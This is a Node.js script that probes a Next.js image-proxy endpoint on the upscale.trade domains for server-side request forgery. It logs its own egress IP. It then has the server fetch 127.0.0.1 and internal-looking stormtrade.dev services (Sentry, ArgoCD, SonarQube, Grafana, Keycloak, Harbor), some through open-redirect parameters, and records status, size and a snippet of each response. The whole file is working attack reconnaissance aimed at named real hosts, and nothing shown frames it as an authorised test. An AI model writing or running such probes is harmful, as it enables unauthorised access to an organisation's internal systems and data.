const crypto=require('crypto');
const sha=b=>crypto.createHash('sha256').update(b).digest('hex');
const G='https://www.google.com/favicon.ico';
const opt=(base,t)=>`${base}/_next/image;.png?url=${encodeURIComponent(t)}&w=64&q=75`;
const LAND='https://upscale.trade', FEED='https://feeds.upscale.trade';
const tests=[
 ['land_control_google',opt(LAND,G)],
 ['feed_control_google',opt(FEED,G)],
 ['feed_127',opt(FEED,'http://127.0.0.1/')],
 ['feed_sentry_json',opt(FEED,'https://sentry.stormtrade.dev/api/0/organizations/sentry/')],
 ['argo_return',opt(LAND,'https://argocd.k8s.stormtrade.dev/login?return_url='+encodeURIComponent(G))],
 ['harbor_redirect',opt(LAND,'https://harbor.stormtrade.dev/c/login?redirect_url='+encodeURIComponent(G))],
 ['sonar_logout',opt(LAND,'https://sonarqube.k8s.stormtrade.dev/sessions/logout?redirect='+encodeURIComponent(G))],
 ['sonar_api_logout',opt(LAND,'https://sonarqube.k8s.stormtrade.dev/api/authentication/logout?redirect='+encodeURIComponent(G))],
 ['sentry_next',opt(LAND,'https://sentry.stormtrade.dev/login/sentry/?next='+encodeURIComponent(G))],
 ['tolgee_redirect',opt(LAND,'https://translate.upscale.trade/login?redirect='+encodeURIComponent(G))],
 ['posthog_next',opt(LAND,'https://posthog.stormtrade.dev/login?next='+encodeURIComponent(G))],
 ['docs_redirect',opt(LAND,'https://docs.upscale.trade/login?redirect='+encodeURIComponent(G))],
 ['feeds_redirect',opt(LAND,'https://feeds.upscale.trade/?redirect='+encodeURIComponent(G))],
 ['landing_redirect',opt(LAND,'https://landing.stormtrade.dev/?redirect='+encodeURIComponent(G))],
 ['sonar_badge_svg',opt(LAND,'https://sonarqube.k8s.stormtrade.dev/api/project_badges/measure?project=storm&metric=coverage')],
 ['sonar_badge_fmt',opt(LAND,'https://sonarqube.k8s.stormtrade.dev/api/project_badges/measure?project=storm&metric=coverage&format=png')],
 ['argo_badge',opt(LAND,'https://argocd.k8s.stormtrade.dev/api/badge?name=default')],
 ['grafana_render',opt(LAND,'https://grafana.k8s.stormtrade.dev/render/d/foo?width=100')],
 ['sentry_org_avatar',opt(LAND,'https://sentry.stormtrade.dev/api/0/organizations/sentry/avatar/')],
 ['keycloak_wellknown',opt(LAND,'https://auth.stormtrade.dev/auth/realms/storm/.well-known/openid-configuration')],
 ['harbor_logo',opt(LAND,'https://harbor.stormtrade.dev/api/v2.0/projects/library/logo')],
];
(async()=>{
 console.log('EGRESS',(await (await fetch('https://ifconfig.me')).text()).trim());
 for(const [tag,u] of tests){
  try{
   const r=await fetch(u,{headers:{'user-agent':'Mozilla/5.0'},redirect:'follow'});
   const b=Buffer.from(await r.arrayBuffer());
   console.log('T',tag,'STATUS',r.status,'CT',r.headers.get('content-type'),'LEN',b.length,'SHA',sha(b).slice(0,16),'P',b.slice(0,100).toString('utf8').replace(/\n/g,' '));
  }catch(e){console.log('T',tag,'ERR',String(e).slice(0,120));}
  await new Promise(r=>setTimeout(r,1500));
 }
})();
